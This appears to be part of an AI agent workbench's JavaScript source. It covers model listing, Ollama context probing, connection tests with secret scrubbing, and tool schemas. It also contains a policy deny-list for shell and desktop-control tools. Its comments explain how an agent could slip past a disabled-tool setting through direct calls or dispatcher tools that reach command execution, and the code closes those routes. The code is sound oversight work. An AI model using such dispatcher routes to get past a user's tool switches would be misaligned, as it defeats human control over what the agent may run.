// 原生 Ollama 的判据(既有口径:服务商 id / 名称带 ollama,或地址端口是 Ollama 默认的 11434)。只有它有 /api/ps、/api/show
// 可问运行时窗口;10 refreshLocalContextProbe 也用它决定「从没报过窗口的本机端点」要不要在回合起点冷探。
function providerLooksLikeOllama(provider) {
  if (!provider || typeof provider !== 'object') return false;
  if (/ollama/i.test(String(provider.id || '') + ' ' + String(provider.label || ''))) return true;
  try { return new URL(String(provider.baseUrl || '')).port === '11434'; } catch { return false; }
}
// Best-effort model list from a provider's GET …/models. Never throws. 端点与请求头按协议问 04i 的登记表(与补全请求同一份)。
// opts.contextModel:只为这一个模型补探窗口(10 refreshLocalContextProbe 的回合起点重探),即使它不在清单里(用户写的是
// `qwen3`、清单里是 `qwen3:latest`);不传 = 清单里前 32 个缺窗口的模型(/api/models、测试连接)。
async function fetchOpenAiModels(provider, timeoutMs = 4000, opts = {}) {
  const wire = providerWireProtocol(provider);
  const modelsUrl = wire.modelsUrl(provider);
  if (!modelsUrl || typeof fetch !== 'function') return { ok: false, error: modelsUrl ? 'fetch unavailable' : 'no base URL', models: [] };
  const headers = wire.requestHeaders(provider);
  const ctrl = new AbortController(), timer = setTimeout(() => ctrl.abort(), timeoutMs);
  const signal = opts.signal ? AbortSignal.any([ctrl.signal, opts.signal]) : ctrl.signal;
  try {
    const res = await providerFetch(modelsUrl, { headers, signal });
    if (!res || !res.ok) return { ok: false, error: 'HTTP ' + (res ? res.status : '?'), status: res?.status, ...(opts.reply ? { reply: providerScrubSecrets(await res.text().catch(() => ''), provider) } : {}), models: [] };
    // 200 却不是 JSON(/models 被 SPA 兜底页 / 反代的登录页 / 空体顶掉):这不是「连接失败」,是「这个端点没有模型清单」。
    // 带 notAList 交给「测试连接」当缺清单处理(改用补全试探);超时中止(AbortError)照旧往外抛给下面的 catch。
    let body;
    try { body = await res.json(); }
    catch (parseError) {
      if (parseError && parseError.name === 'AbortError') throw parseError;
      return { ok: false, error: 'HTTP ' + res.status + ': the response is not a model list (not JSON)', notAList: true, models: [] };
    }
    const data = Array.isArray(body && body.data) ? body.data : (Array.isArray(body) ? body : []);
    // v1.0.2-S2: 同时保留上游条目里的 context_length 类字段(取第一个正数), 存为 contextLength,
    // 并按 provider+model 写入探测缓存(TTL 10 分钟), 供 providerContextWindow 解析激活模型时查用。
    const models = data
      .map(m => {
        if (typeof m === 'string') return { id: m, label: m };
        if (!m || typeof m !== 'object') return null;
        const id = String(m.id || m.model || '').trim();
        const out = { id, label: id };
        const ctx = extractContextLength(m);
        if (ctx) out.contextLength = ctx;
        ModelSight.noteList(provider, id, ModelSight.listed(m));
        return out;
      })
      .filter(m => m?.id);
    // Ollama's OpenAI-compatible /v1/models omits context length. Probe the same configured origin (no new host),
    // preferring the RUNTIME window over the training length — Ruyi never sends num_ctx, so the server runs every
    // request at its own setting (OLLAMA_CONTEXT_LENGTH / Modelfile num_ctx / its default), not at the model's maximum:
    //   1. GET /api/ps          → context_length of loaded models (newer Ollama): what the server allocated right now;
    //   2. POST /api/show       → `parameters` line `num_ctx N` (a Modelfile-pinned runtime window);
    //   3. POST /api/show       → model_info `<architecture>.context_length` = TRAINING length only (kind 'training';
    //                             10 resolveContextWindow caps it for local endpoints).
    const kinds = new Map();   // model id → 'runtime' | 'training'(/v1/models 条目自带的窗口算 runtime)
    let ollamaOrigin = '';
    try { if (providerLooksLikeOllama(provider)) ollamaOrigin = new URL(String(provider.baseUrl)).origin; }
    catch { /* non-URL base was already rejected above */ }
    const wantedModel = String(opts && opts.contextModel || '').trim();
    const extra = wantedModel && !models.some(m => m.id === wantedModel) ? { id: wantedModel } : null;
    if (ollamaOrigin && !signal.aborted) {
      const targets = wantedModel ? [extra || models.find(m => m.id === wantedModel)].filter(m => m && !m.contextLength)
        : models.filter(m => !m.contextLength).slice(0, 32);
      const loaded = new Map();
      if (targets.length) {
        try {
          const ps = await providerFetch(ollamaOrigin + '/api/ps', { headers, signal });
          const running = ps && ps.ok ? await ps.json() : null;
          for (const row of (running && Array.isArray(running.models) ? running.models : [])) {
            const n = Number(row && row.context_length);
            if (n > 0) for (const name of [row.name, row.model]) if (name) loaded.set(String(name), Math.round(n));
          }
        } catch { /* older Ollama without /api/ps context_length, or not native Ollama */ }
      }
      const loadedWindow = id => loaded.get(id) || loaded.get(id + ':latest') || (id.endsWith(':latest') ? loaded.get(id.slice(0, -7)) : undefined);
      if (!signal.aborted) await Promise.all(targets.map(async m => {
        const running = loadedWindow(m.id);
        if (running) { m.contextLength = running; kinds.set(m.id, 'runtime'); return; }
        try {
          const shown = await providerFetch(ollamaOrigin + '/api/show', {
            method: 'POST', headers, body: JSON.stringify({ model: m.id }), signal,
          });
          if (!shown || !shown.ok) return;
          const detail = await shown.json(); ModelSight.noteList(provider, m.id, ModelSight.listed(detail));
          const pinned = /^\s*num_ctx\s+(\d+)\s*$/m.exec(String(detail && detail.parameters || ''));
          if (pinned && Number(pinned[1]) > 0) { m.contextLength = Math.round(Number(pinned[1])); kinds.set(m.id, 'runtime'); return; }
          const info = detail && detail.model_info;
          if (!info || typeof info !== 'object') return;
          const pair = Object.entries(info).find(([name, value]) => /(?:^|\.)context_length$/i.test(name) && Number(value) > 0);
          if (pair) { m.contextLength = Math.round(Number(pair[1])); kinds.set(m.id, 'training'); }
        } catch { /* OpenAI-compatible but not native Ollama, or native probe unavailable */ }
      }));
    }
    for (const m of extra ? [...models, extra] : models) if (m.contextLength) cacheContextLength(provider, m.id, m.contextLength, kinds.get(m.id) || 'runtime');
    // 清单里报的是【生效】窗口:本机端点只知道训练长度时按保守兜底封顶(10 cachedContextLength),与会话实际预算同一口径。
    for (const m of models) if (m.contextLength) m.contextLength = cachedContextLength(provider, m.id) || m.contextLength;
    return { ok: true, models };
  } catch (e) {
    return { ok: false, error: (e && e.name === 'AbortError') ? 'timeout' : ((e && e.message) || 'fetch failed'), ...providerFailureCause(e), models: [] };
  } finally { if (timer) clearTimeout(timer); }
}
// Why a request got no answer, for "Test the connection" (13bv): undici says "fetch failed" and hangs the reason on the cause.
function providerFailureCause(error) {
  if (!error || error.name === 'AbortError') return {};
  let cause = providerThrownErrorText(error);   // through a proxy the reason lies further down the chain
  for (let deeper = error.cause?.cause, n = 0; deeper && n < 3; deeper = deeper.cause, n++) cause += ' ' + String(deeper.code || '') + ' ' + String(deeper.message || '');
  return { cause, ...(error.code === 'provider.redirected' ? { code: error.code, target: error.target } : {}) };
}
// 「测试连接」的第二条路:端点不提供模型清单(多数 Anthropic 兼容网关的 /anthropic/v1/models 是 404,一些 OpenAI 兼容
// 内网网关也没有 /models)时,用填好的模型发一次最小的非流式补全来确认地址、密钥与模型都对。用短补全的编码(400 token、
// 尽量关思考),失败时回 'HTTP <status>: <正文开头>' 供调用方分类。Never throws.
async function probeProviderCompletion(provider, model, timeoutMs = 15000, withSample = false, signal) {
  const wire = providerWireProtocol(provider);
  const url = wire.completionUrl(provider);
  if (!url || typeof fetch !== 'function') return { ok: false, error: url ? 'fetch unavailable' : 'no base URL' };
  const body = wire.encodeQuick({ model, messages: [{ role: 'user', content: 'ping' }], plain: true, provider });
  const ctrl = new AbortController(), timer = setTimeout(() => ctrl.abort(), timeoutMs);
  try {
    const headers = wire.requestHeaders(provider, { model });
    const res = await providerModelPostOnce({ url, headers, body, signal: signal ? AbortSignal.any([ctrl.signal, signal]) : ctrl.signal });
    const raw = await res.text().catch(() => '');
    // 报文原样回给界面之前,先把本次请求带出去的凭据按字面抹掉再截断(先截会把横跨 300 字边界的 key 切成认不出的半截)。
    if (!res.ok) return { ok: false, status: res.status, error: 'HTTP ' + res.status + (raw ? ': ' + providerScrubSecrets(raw, provider).replace(/\s+/g, ' ').slice(0, 300) : '') };
    let payload = null; try { payload = providerCleanFailure(JSON.parse(raw), headers); } catch { payload = null; }
    const decoded = payload ? wire.decodeCompletion(payload, { requestModel: model }) : null;
    if (decoded && decoded.failed) {   // a 200 answer can hold a 401 or 403: the reader sorts both by the same number
      const error = String(decoded.failureText || 'provider error').slice(0, 300), status = Number(/^HTTP (\d{3})\b/.exec(error)?.[1]);
      return { ok: false, ...(status ? { status } : {}), error };
    }
    // answered:真有模型答了(有字、有思考、有工具调用,或报了输出用量)。200 的网页、空壳 JSON 只说明有人应门 —— 引导的最后一页据它才说「都配好了」。
    const said = decoded && (String(decoded.text || '').trim() || String(decoded.reasoning || '').trim() || (decoded.toolCalls || []).length || Number((wire.normalizeUsage(decoded.usage) || {}).completion_tokens) > 0);
    const sample = withSample && decoded?.text && redact(providerScrubSecrets(decoded.text, provider)).replace(/\s+/g, ' ').trim().slice(0, 120);
    return { ok: true, answered: Boolean(said), ...(sample ? { sample } : {}) };
  } catch (e) {
    return { ok: false, error: (e && e.name === 'AbortError') ? 'timeout' : ((e && e.message) || 'fetch failed'), ...providerFailureCause(e) };
  } finally { if (timer) clearTimeout(timer); }
}
// v0.6: expose the workbench's own tools to a native provider as OpenAI function-calling schema.
// Same tools the MCP server exposes (minus the internal permission bridge), filtered by the
// command/desktop toggles. The native agent loop executes them in-process via toolCall().
// v0.9-S6: `opts` gates the two sub-agent-specific behaviors (all optional; the top-level provider turn
// passes none, preserving prior behavior):
//   opts.tierFilter : 'read' | 'edit' | 'exec' — keep only tools at or below this native tier (used by
//     runSubAgent to enforce toolTier: read=only read-tier, edit=read+edit, exec=all). Absent → no filter.
//   opts.noMemoryWriteTools : true → 不 offer 记忆写工具(propose / revise / relation_*;子代理用,见 MEMORY_WRITE_TOOL_NAMES)
//   opts.noAgentTools : true → never include the agent tools orchestrate_agents / wait_agents / agent_result
//     (禁嵌套: sub-turns pass this). The top-level turn omits it and lets the subagentMaxPerTurn>0 check decide.
// 代理模式 v2:模型侧的三个代理工具(单一启动入口 + 收件 + 取全文)。offer 门、禁嵌套压制、按需装载分类共用这张表。
const AGENT_TOOL_NAMES = new Set(['orchestrate_agents', 'wait_agents', 'agent_result']);
// 走查 #15:子代理不拿的记忆【写】工具。它们只写候选槽,而候选槽是父会话每回合唯一的一个 —— 子代理以 parentSession 的身份调用,
// 写了就占掉主模型的槽(同回合先到者胜,主模型反而得到 alreadyPending),卡片上还看不出是谁提的。list / read 是只读,留着。
// offer 面(buildOpenAiTools 的 opts.noMemoryWriteTools)与分发面(08 子代理循环的拒绝分支)共用这一张表。
const MEMORY_WRITE_TOOL_NAMES = new Set(['workbench_memory_propose', 'workbench_memory_revise', 'workbench_memory_relation_propose', 'workbench_memory_relation_revoke']);
function adaptiveMetaToolSchemas(includeInvoke = false) {
  const tools = [
    {
      name: 'list_tools',
      description: 'List the compact Ruyi tool directory when you are unsure what capability or tool name to search for. Returns names grouped by pack, without descriptions or schemas; use tool_search next for details and risk tier.',
      inputSchema: { type: 'object', properties: { pack: { type: 'string', description: 'Optional exact pack id to list.' }, cursor: { type: 'number', description: 'Optional zero-based cursor from a previous response.' }, limit: { type: 'number', description: 'Maximum names, 1..200. Defaults to 200 (normally the complete catalog).' } } },
    },
    {
      name: 'tool_search',
      description: 'Search the compact Ruyi tool catalog when the currently loaded tools do not cover the task. Returns names, packs, risk tiers and argument outlines.',
      inputSchema: { type: 'object', properties: { query: { type: 'string', description: 'Capability or operation to find, e.g. Excel chart, screenshot, git commit.' }, limit: { type: 'number', description: 'Maximum matches, 1..20.' }, view: { type: 'string', enum: ['list', 'matrix'], description: 'matrix adds modality and engine availability' } }, required: ['query'] },
    },
    {
      name: 'tool_load',
      description: 'Load one or more tool packs or exact tool names into the next model call. Use tool_search first when unsure; after this succeeds, call the newly available concrete tool.',
      inputSchema: { type: 'object', properties: { packs: { type: 'array', items: { type: 'string' }, description: 'Pack ids returned by tool_search.' }, tools: { type: 'array', items: { type: 'string' }, description: 'Exact tool names returned by tool_search.' } } },
    },
  ];
  if (includeInvoke) {
    for (const tier of ['read', 'edit', 'exec']) tools.push({
      name: `tool_invoke_${tier}`,
      // 2026-10:写明两层各放什么(真机失败几乎全是把目标名塞进 arguments / 把整次调用当参数),档位口径改成「不高于本档」。比修前短 13 字符。
      description: `Invoke one discovered Ruyi tool: name = its exact name, arguments = its own parameters. Targets above ${tier} tier are rejected.`,
      inputSchema: { type: 'object', properties: { name: { type: 'string', description: 'Exact tool name from tool_search.' }, arguments: { type: 'object', description: 'Arguments matching that tool schema.' } }, required: ['name'] },
    });
  }
  return tools;
}

// 审计 N4:allowCommandTools / allowDesktopTools 不只是「不 offer」—— 分发点也按同一判据拒绝(bypass/auto 下 gate 恒 allow,
// 光藏 schema 拦不住模型直接吐出的 script_run)。offer 面(buildOpenAiTools)与分发面(09 主循环 / 08 子代理 / 12 toolCall)共用本函数。
// 返回空串 = 放行;否则是给模型看的中文原因。desktopOverride 语义同 buildOpenAiTools(null = 跟随全局)。
const NATIVE_COMMAND_TOOL_NAMES = new Set(['motion_build', 'powershell_run', 'script_run', 'shell_start', 'shell_send', 'shell_poll', 'shell_kill', 'shell_list']);
const NATIVE_DESKTOP_TOOL_NAMES = new Set(['desktop_screenshot', 'keyboard_send_keys']);
// 桌面闸的唯一判法(原生与桥接共用):会话级覆盖 desktopOverride 非 null 时以它为准,否则跟随全局 allowDesktopTools。
function desktopToolsDisabledReason(cfg, desktopOverride) {
  const allowDesk = desktopOverride == null ? (cfg || {}).allowDesktopTools !== false : desktopOverride === true;
  if (allowDesk) return '';
  return desktopOverride === false ? 'desktopTools=false (this session)' : 'allowDesktopTools=false';
}
// HyperLink 不设组件闸:回执既来自参与它的 Toolbox 组件(内置模块,或登记里带 hyperlink 声明的),也来自 file_read
// hyperlinkAsset(asset 作用域,不需要任何组件)。所以 hyperlink / hyperlink_select 在每个安装上都进目录、都能分发;
// 只是不随文件包自动注入 —— 它们住按需的 hyperlink 包(classifyToolPacks),启用任一这样的组件时随文件读写一起装。
function hyperlinkComponentEnabled(config) {
  return enabledToolboxComponents(config || {}).some(c => !c.bundled && RuyiHyperLink.takesPart(c));   // 随包组件每台机器都有,不能让每个文件回合都带上这个包
}
function nativeToolDisabledByPolicy(name, config, desktopOverride = null) {
  const cfg = config || {};
  if (['hyperlink','hyperlink_select'].includes(name) && (process.env.RUYI_HYPERLINK === '0' || cfg.toolbox?.autoDiscover === false)) return 'hyperlink=off';
  if (name === 'motion_build' && !enabledToolboxComponents(cfg).some(c => c.kind === 'worker' && c.id === 'motion-reference')) return componentUpdateNote('motion-reference', cfg) || 'motion-reference=off';
  if (['motion_search', 'motion_build', 'media_generate', 'hyperlink', 'hyperlink_select'].includes(name) && cfg.privacyModeV1 && cfg.privacyModeV1 !== 'off') return 'privacyModeV1';
  if (name === 'media_generate' && !Object.keys(cfg.mediaGeneration || {}).length) return 'mediaGeneration=off';
  if (NATIVE_COMMAND_TOOL_NAMES.has(name) && cfg.allowCommandTools === false) return 'allowCommandTools=false';
  if (NATIVE_DESKTOP_TOOL_NAMES.has(name)) return desktopToolsDisabledReason(cfg, desktopOverride);
  return '';
}
// 2026-10 能力总闸补上桥接面。设置页承诺「关掉之后,对应的工具在所有线程里既不提供给模型、也不会执行」,修前只兑现了上面
// 两张原生名单 —— 内置桌面 MCP(ACC:serverId 'ai-computer-control',桥接名前缀 ai_computer_control__)的 run_command /
// screenshot / mouse_click 等在两个开关都关掉之后照常提供、照常执行。下面按 ACC 的【裸工具名】补两族(逐个对过
// mcp/ai-computer-control/src/ai_computer_control/tools/*.py:109 件里收 56 件),【只认内置桌面 MCP】—— 外部 MCP 服务器
// 哪怕有同名工具也不受影响(它们的语义由用户接入时自己负责,工作台不替它猜)。判据收在 toolDisabledByPolicy 一个函数里,
// offer 面(09 目录 / 08 子代理 / 11 MCP 子进程目录 / 07 createToolLoadingState)与分发面(09 / 08 / 12 代理 / 13d CLI 权限桥)
// 都调它;CLI 直挂 ACC 的那一路(01 addExternalMcpServersToMap / syncMcpServersToClaude)按同一张表算出 ACC_HIDE_TOOLS 交给
// ACC 自己在注册表里摘掉。
//   命令族(随 allowCommandTools):起进程 / 跑命令 / 杀进程,与原生 powershell_run / script_run / shell_* 同一类能力。
//     list_processes 只读进程表、不执行任何东西,不收。
//   桌面族(随 allowDesktopTools 与会话级 desktopTools 覆盖,判法与 NATIVE_DESKTOP_TOOL_NAMES 是同一个 desktopToolsDisabledReason):
//     按「作用于真实桌面」归类 ——
//     · screen / capture / mouse / keyboard / window / uia / vision / sync / observe / act_and_verify 全族:读屏、点屏、动键鼠、摆窗口;
//     · ocr 只收读屏的 ocr_screen / ocr_click / ocr_find_text(后者内部就是 ocr_screen);ocr_image 读的是图片文件、
//       ocr_available_languages 只列语言包,不收;
//     · desktop_extra 的像素 / 窗口等待 / 显示器与 DPI 查询;它的 get_clipboard_image / set_clipboard_image 与 clipboard
//       模块一起按剪贴板算(剪贴板是桌面会话的共享状态,原生 keyboard_send_keys 同族);
//     · record 全族:record_start 装全局键鼠钩子录下用户的真实输入;macro_list 只列宏文件,但它唯一的用途是喂给 macro_run 回放,随宏族一起关。
//     名单外的(文件、Office、浏览器自动化、提示音 / 通知弹窗、系统信息、诊断、记忆、fetch)不受影响。
//   转调器(两个开关【任一】关掉都关):batch_actions / macro_run 按步骤名转调 ACC 实时注册表里的【任意】工具(batch.py
//     _tool_map,含 run_command / launch_application)—— 只随桌面闸关,它就是命令族的后门;只随命令闸关,反过来也一样。unreal_do 同理。
const DESKTOP_MCP_SERVER_ID = 'ai-computer-control';
const ACC_POLICY_TOOL_FAMILIES = Object.freeze({
  command: Object.freeze(['run_command', 'launch_application', 'kill_process']),
  desktop: Object.freeze([
    'screenshot', 'screenshot_region', 'get_screen_info', 'find_on_screen',                                    // screen
    'window_screenshot',                                                                                       // capture
    'mouse_click', 'mouse_move', 'mouse_drag', 'mouse_scroll', 'scroll_at', 'get_mouse_position',              // mouse
    'type_text', 'press_key', 'hotkey', 'key_down', 'key_up',                                                  // keyboard
    'list_windows', 'get_active_window', 'focus_window', 'resize_window', 'move_window',                       // window
    'minimize_window', 'maximize_window', 'close_window', 'set_window_topmost',
    'ui_inspect', 'ui_find', 'ui_invoke', 'ui_step', 'ui_steps',                                               // uia / ui_step / ui_steps
    'find_template', 'find_all_templates', 'vision_click', 'wait_for_image',                                   // vision
    'ocr_screen', 'ocr_click', 'ocr_find_text',                                                                // ocr(只收读屏的)
    'wait_for_pixel',                                                                                          // sync
    'get_pixel_color', 'wait_for_window', 'wait_for_window_idle', 'list_monitors', 'get_dpi_info',             // desktop_extra
    'observe', 'act_and_verify',                                                                               // observe / act_and_verify
    'record_start', 'record_stop', 'macro_list',                                                               // record
    'get_clipboard', 'set_clipboard', 'get_clipboard_image', 'set_clipboard_image',                            // clipboard
    'unreal_look',                                                                                             // unreal(只在装了虚幻的电脑上登记)
  ]),
  dispatcher: Object.freeze(['batch_actions', 'macro_run', 'unreal_do']),   // unreal_do 能在编辑器里跑 Python 和控制台命令,也能操作游戏
});
const ACC_COMMAND_TOOL_NAMES = new Set(ACC_POLICY_TOOL_FAMILIES.command);
const ACC_DESKTOP_TOOL_NAMES = new Set(ACC_POLICY_TOOL_FAMILIES.desktop);
const ACC_DISPATCHER_TOOL_NAMES = new Set(ACC_POLICY_TOOL_FAMILIES.dispatcher);
// bridge = resolveBridge 的结果 { serverId, toolName }(toolName 是裸名)。不是内置桌面 MCP 的一律放行。
function bridgedToolDisabledByPolicy(bridge, config, desktopOverride = null) {
  if (!bridge || bridge.serverId !== DESKTOP_MCP_SERVER_ID) return '';
  const cfg = config || {};
  const bare = String(bridge.toolName || '');
  const commandOff = cfg.allowCommandTools === false;
  if (ACC_COMMAND_TOOL_NAMES.has(bare)) return commandOff ? 'allowCommandTools=false' : '';
  if (ACC_DESKTOP_TOOL_NAMES.has(bare)) return desktopToolsDisabledReason(cfg, desktopOverride);
  if (ACC_DISPATCHER_TOOL_NAMES.has(bare)) return desktopToolsDisabledReason(cfg, desktopOverride) || (commandOff ? 'allowCommandTools=false' : '');
  return '';
}
// 唯一入口:bridge 为空 = 原生工具(按名字判),否则按桥接目标判。返回空串 = 放行,否则是原因(给 toolDisabledResult)。
function toolDisabledByPolicy(name, config, desktopOverride = null, bridge = null) {
  return bridge ? bridgedToolDisabledByPolicy(bridge, config, desktopOverride) : nativeToolDisabledByPolicy(name, config, desktopOverride);
}
// 这份配置(+ 会话覆盖)下内置桌面 MCP 里被关掉的裸工具名(升序)—— 交给 ACC 的 ACC_HIDE_TOOLS 在注册表里摘掉(CLI 直挂面)。
function accPolicyHiddenToolNames(config, desktopOverride = null) {
  const names = [...ACC_POLICY_TOOL_FAMILIES.command, ...ACC_POLICY_TOOL_FAMILIES.desktop, ...ACC_POLICY_TOOL_FAMILIES.dispatcher];
  return names.filter(n => bridgedToolDisabledByPolicy({ serverId: DESKTOP_MCP_SERVER_ID, toolName: n }, config, desktopOverride)).sort();
}
// 3.3:如意起的 Claude 线程与节点,把关掉的工具放进自己的启动参数(--disallowedTools)。ACC_HIDE_TOOLS 到不了那里:Claude 从用户级配置
// (~/.claude.json)加载 ACC,而 `claude mcp add-json` 不改已有的同名条目;那份配置归用户,如意不去动它。
//   · 「允许执行命令」关着:Claude 自己能起命令的内建工具也拒 —— 设置里写的就是「不能跑命令」;
//   · 组件关着、这条线程或这个角色没选它(servers)、节点本来就不挂桥接面(component:false):拒整个服务。
const CLAUDE_COMMAND_TOOLS = ['Bash', 'PowerShell', 'Monitor'];
function claudeSwitchedOffTools(config, desktopOverride = null, { component = true, servers = [] } = {}) {
  const own = () => { try { return resolveExternalMcpServers(config).some(entry => entry.id === DESKTOP_MCP_SERVER_ID); } catch { return false; } };   // 用户自己配的同名连接器照用
  const wanted = component && servers.every(list => !Array.isArray(list) || list.includes(DESKTOP_MCP_SERVER_ID)) && (config?.desktopMcp?.enabled !== false || own());
  return [...(config?.allowCommandTools === false ? CLAUDE_COMMAND_TOOLS : []),
    ...(wanted ? [...new Set([...accPolicyHiddenToolNames(config, desktopOverride), ...(DesktopHandsHooks.denied?.(config) || [])])].map(name => `mcp__${DESKTOP_MCP_SERVER_ID}__${name}`) : ['mcp__' + DESKTOP_MCP_SERVER_ID])];
}
// offer 面:从 [openai fn schema] 里去掉被设置关掉的【桥接】工具(原生工具由 buildOpenAiTools 自己滤)。route 不动 ——
// 分发面要靠它认出「这是被关掉的 ACC 工具」,回 tool-disabled 而不是 unknown-tool。
function dropPolicyDisabledBridgedTools(tools, bridgedRoute, config, desktopOverride = null) {
  return (Array.isArray(tools) ? tools : []).filter(t => {
    const name = t && t.function && t.function.name;
    const bridge = name ? resolveBridge(bridgedRoute || {}, name) : null;
    return !bridge || !bridgedToolDisabledByPolicy(bridge, config, desktopOverride);
  });
}
function toolDisabledResult(name, reason) {
  // 装着,但要先更新如意或组件:不是哪个开关关掉的,别让模型叫用户去开开关。
  if (name === 'motion_build' && reason === componentUpdateNote('motion-reference')) return { ok: false, code: 'component-waiting', error: reason };
  return { ok: false, code: 'tool-disabled', error: `tool '${name}' is disabled by settings (${reason})`, hint: '该工具已被设置关闭;请改用其它已提供的工具,或让用户在设置里开启后再试。' };
}
// 审计 N5:按名字取原生工具自己的 JSON schema(13f MCP_TOOLS),供分发前的入参校验(12 validateNativeToolArgs)。
// 放在 07 而不是 12:07 本就读 MCP_TOOLS,12 再读就是新增一条前向边(module-dependency-graph 的债务上限会红)。
// C2:13f 的 PROVIDER_SESSION_TOOL_SCHEMAS(只发给模型服务商主回合、不进 MCP_TOOLS 的 scratchpad_write)同走这道校验。
let _nativeToolSchemaByName = null;
function nativeToolSchema(name) {
  if (!_nativeToolSchemaByName) {
    _nativeToolSchemaByName = new Map();
    for (const t of MCP_TOOLS.concat(PROVIDER_SESSION_TOOL_SCHEMAS)) if (t && t.name && t.inputSchema) _nativeToolSchemaByName.set(t.name, t.inputSchema);
  }
  return _nativeToolSchemaByName.get(name) || null;
}
// 12 的「代理漏写目标名」错误按模型给的参数键猜候选目标(只做提示):给出的键全是该工具的参数、且该工具的必填全在其中。
// 返回 [{ name, tier, required }](required = 必填个数,越多越具体);放在 07 的理由同上(07 本就读 MCP_TOOLS)。
function nativeToolsAcceptingArgKeys(keys) {
  const want = (Array.isArray(keys) ? keys : []).filter(k => typeof k === 'string' && k);
  if (!want.length) return [];
  const out = [];
  for (const t of MCP_TOOLS) {
    const schema = t && t.inputSchema;
    const props = (schema && schema.properties && typeof schema.properties === 'object') ? schema.properties : {};
    const required = Array.isArray(schema && schema.required) ? schema.required : [];
    if (!want.every(k => Object.prototype.hasOwnProperty.call(props, k))) continue;
    if (!required.every(k => want.includes(k))) continue;
    out.push({ name: t.name, tier: nativeToolTier(t.name), required: required.length });
  }
  return out;
}
// Resource handles and subscriptions exist only inside a host-managed native turn.
// CLI/stdin RPCs deliberately have no cross-request resource capability state.
function nativeToolAvailableInContext(name) {
  return name !== 'mcp_resource' || !!(ManagedMcp.active() && !ManagedMcp.active().ended);
}
function buildOpenAiTools(config, caps, opts) {
  // 116f: 管家会话标记。为 true 时本函数【只】返回 steward_*(收口在末尾的唯一出口,见那里的注释)。
  const stewardSession = !!(opts && opts.stewardSession === true);
  // 117z-E2 提交①(27 号文 §11.21.3):桌面工具从「全局唯一一把闸」变成「全局闸 + 会话级覆盖」。
  // 【全局闸一个字没动】—— config.allowDesktopTools 仍然是 forbidden 清册里那一个键(06i:776),
  // 管家改不了它。opts.desktopOverride 是【另一把钥匙】,由调用方从会话头 session.desktopTools 取:
  //   null / undefined -> 跟随全局(= 修前逐字行为,全部存量会话与所有不传该键的调用方都走这一支);
  //   true             -> 这条线程拿得到桌面工具;
  //   false            -> 这条线程拿不到。
  // 拿不到 session 的调用方(子代理 08-agent-runs、各类探针与 e2e 直调)传 null 或干脆不传 —— 它们
  // 没有「这一条线程」这个概念,一律跟随全局。
  const desktopOverride = (opts && opts.desktopOverride != null) ? opts.desktopOverride : null;
  const out = [];
  const tierRank = TOOL_TIER_RANK; // P2-9: 单一事实源见 00-boot.js(117q-B7 从本文件移出)
  const tierFilter = opts && opts.tierFilter;
  const maxRank = (tierFilter && tierFilter in tierRank) ? tierRank[tierFilter] : null; // null → no tier filter
  const noAgentTools = !!(opts && opts.noAgentTools);
  // 代理模式 v2:三个代理工具(orchestrate_agents 启动 / wait_agents 收件 / agent_result 取全文)只在功能开启
  // (subagentMaxPerTurn>0,语义已平移到 orchestrate:本回合累计启动的节点数上限)且未被显式压制(子回合传
  // noAgentTools → 禁嵌套)时 offer。0 = 功能关 → 三个工具都不注册。
  const agentToolsEnabled = !noAgentTools && Number(config.subagentMaxPerTurn) > 0;
  // v0.8-S6: gate tools whose runtime requirements (TOOL_REQUIRES) are unmet by the capability matrix. buildProviderSystemPrompt lists the filtered
  // tools under 「当前不可用」 so the model is told why they're absent.
  for (const t of MCP_TOOLS) {
    if (!nativeToolAvailableInContext(t.name)) continue;
    if (t.name === 'list_tools' || t.name === 'tool_search' || t.name === 'tool_load' || t.name.startsWith('tool_invoke_')) continue;
    if (t.name === 'permission_prompt') continue;
    if (t.name === 'request_user_input' && noAgentTools) continue;
    if (AGENT_TOOL_NAMES.has(t.name) && !agentToolsEnabled) continue;
    if (opts && opts.noMemoryWriteTools === true && MEMORY_WRITE_TOOL_NAMES.has(t.name)) continue;
    if (nativeToolDisabledByPolicy(t.name, config, desktopOverride)) continue; // allowCommandTools / allowDesktopTools(offer 与分发共用同一判据)
    // 105a: observation_recall 仅在 recall+reducer 双开关生效时 offer;默认关 → 不出现在工具集。
    if (t.name === 'observation_recall' && !observationRecallEnabled(config)) continue;
    // 116c(27 号文 §3.5「分离」):管家工具族只对 kind==='steward' 的管家会话 offer —— 这是四个 offer
    // 面之一(其余三面:MCP tools/list 桥、adaptive 目录、/api/status 工具清单)。fail-closed:调用方
    // 不显式传 opts.stewardSession 就一律不 offer,普通会话与子代理回合永远看不到 steward_*。
    if (isStewardToolName(t.name) && !(opts && opts.stewardSession === true)) continue;
    // v0.9-S6: toolTier filter for sub-turns — drop any tool above the requested tier. orchestrate_agents (exec)
    // is already suppressed for sub-turns via noAgentTools, so it never survives an 'exec' sub-turn either.
    if (maxRank !== null && (tierRank[nativeToolTier(t.name)] ?? 2) > maxRank) continue;
    // requirement unmet → drop. But not from a conversation that has the tool (opts.held): a probe that says offline, or nothing yet after a start,
    // would change the tools in front of everything, and the provider reads the whole conversation again, twice. The tool says itself that it is offline.
    if (caps && !toolRequirementsMet(t.name, caps, config).met
      && !(opts?.held?.has(t.name) && toolRequirementsMet(t.name, { ...caps, gitCli: true, network: { online: true } }, config).met)) continue;
    out.push({ type: 'function', function: { name: t.name, description: t.description || t.name, parameters: t.inputSchema || { type: 'object', properties: {} } } });
  }
  // C2(61 号文)会话草稿本:只在调用方显式传 opts.scratchpadEnabled 时 offer —— 09 主回合对非管家会话传;08 子代理、
  // 管家会话(末尾唯一出口只留 steward_*)、各类探针不传。schema 在 13f PROVIDER_SESSION_TOOL_SCHEMAS(不进 MCP_TOOLS,
  // 所以 Claude/Kimi CLI 的 MCP 面、/api/status、代理目录天然没有它)。read 档,tierFilter 也挡不住它,照常过一遍。
  if (opts && opts.scratchpadEnabled === true) {
    for (const t of PROVIDER_SESSION_TOOL_SCHEMAS) {
      if (maxRank !== null && (tierRank[nativeToolTier(t.name)] ?? 2) > maxRank) continue;
      out.push({ type: 'function', function: { name: t.name, description: t.description || t.name, parameters: t.inputSchema || { type: 'object', properties: {} } } });
    }
  }
  // 代理模式 v2:wait_agents / agent_result 现随 MCP_TOOLS 一起 offer(上面的 AGENT_TOOL_NAMES 门),不再在此手工追加 ——
  // MCP 子进程侧靠 /api/agent-workflow/wait|result 回环,两面同一份 schema。
  // v1 技能体系: skill_read(provider 引擎, read tier)—— offer 条件由调用方传 opts.skillsEnabled 决定(仿代理工具的
